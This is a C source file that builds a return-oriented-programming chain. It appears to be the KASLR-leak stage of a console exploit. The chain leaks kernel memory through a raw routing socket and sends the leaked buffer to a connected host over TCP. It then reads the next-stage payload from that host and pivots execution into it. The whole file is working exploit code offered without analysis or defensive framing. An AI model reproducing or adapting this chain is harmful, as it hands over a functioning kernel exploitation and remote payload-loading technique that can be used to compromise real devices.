#include "bp_kaslr.h"

void bp_kaslr_build(bp_rop *r, uint64_t conn_fd_addr, uint64_t payload_dest) {
    const bp_lk_t *lk = r->f->lk;
    const bp_scenet_t *sn = r->f->sn;

    /* Route socket via raw socket(AF_ROUTE, SOCK_RAW, 0). */
    bp_rop_set_args(r, BP_AF_ROUTE, BP_SOCK_RAW, 0);
    bp_rop_call_lk(r, lk->socket);

    size_t s_w = bp_rop_store_slot(r);
    size_t s_r = bp_rop_store_slot(r);

    /* write(route_fd, rtm_buf, 0x1EF) */
    size_t t_w = bp_rop_target(r);
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rdx(r, 0x1EF);
    size_t rsi_w = bp_rop_pos(r) + 8;
    bp_rop_pop_rsi(r, 0);
    bp_rop_call_lk(r, lk->write);

    bp_rop_sleep(r, 100000);

    /* read(route_fd, rtm_buf, 0x1EF) */
    size_t t_r = bp_rop_target(r);
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rdx(r, 0x1EF);
    size_t rsi_r = bp_rop_pos(r) + 8;
    bp_rop_pop_rsi(r, 0);
    bp_rop_call_lk(r, lk->read);

    bp_rop_link(r, s_w, t_w);
    bp_rop_link(r, s_r, t_r);

    /* sendnotif("KASLR OK") */
    size_t notif1 = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_call_n(r, sn->sendnotif);

    /* memcpy conn_fd → tcp_write fd slot */
    bp_rop_nop(r);
    size_t mcpy1_dst = bp_rop_pos(r) + 8;
    bp_rop_set_args(r, 0, conn_fd_addr, 8);
    bp_rop_call_n(r, sn->plt_memcpy);

    /* memcpy conn_fd → tcp_read fd slot */
    bp_rop_nop(r);
    size_t mcpy2_dst = bp_rop_pos(r) + 8;
    bp_rop_set_args(r, 0, conn_fd_addr, 8);
    bp_rop_call_n(r, sn->plt_memcpy);

    /* write(conn_fd, rtm_buf, 0x1EF) → send full leak buffer to host */
    size_t tcp_w_fd = bp_rop_target(r);
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rdx(r, 0x1EF);
    size_t rsi_send = bp_rop_pos(r) + 8;
    bp_rop_pop_rsi(r, 0);
    bp_rop_call_lk(r, lk->write);

    bp_rop_sleep(r, 5000000);

    /* read(conn_fd, payload_dest, 0x8000) → next payload */
    bp_rop_nop(r);
    size_t tcp_r_fd = bp_rop_target(r);
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rdx(r, 0x8000);
    size_t rsi_recv = bp_rop_pos(r) + 8;
    bp_rop_pop_rsi(r, 0);
    bp_rop_call_lk(r, lk->read);

    /* pivot to payload */
    size_t pivot_base = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_pivot(r);

    bp_rop_set(r, mcpy1_dst, bp_rop_addr(r, tcp_w_fd));
    bp_rop_set(r, mcpy2_dst, bp_rop_addr(r, tcp_r_fd));

    /* Data section */
    uint8_t rtm[0x1EF];
    bp_rtm_get(rtm);
    size_t rtm_off = bp_rop_place(r, rtm, sizeof(rtm));
    size_t msg1_off = bp_rop_place(r, "KASLR OK\x00", 9);

    bp_rop_set(r, rsi_w, bp_rop_addr(r, rtm_off));
    bp_rop_set(r, rsi_r, bp_rop_addr(r, rtm_off));
    bp_rop_set(r, rsi_send, bp_rop_addr(r, rtm_off));
    bp_rop_set(r, notif1, bp_rop_addr(r, msg1_off));
    bp_rop_set(r, rsi_recv, payload_dest);
    bp_rop_set(r, pivot_base, payload_dest);
}
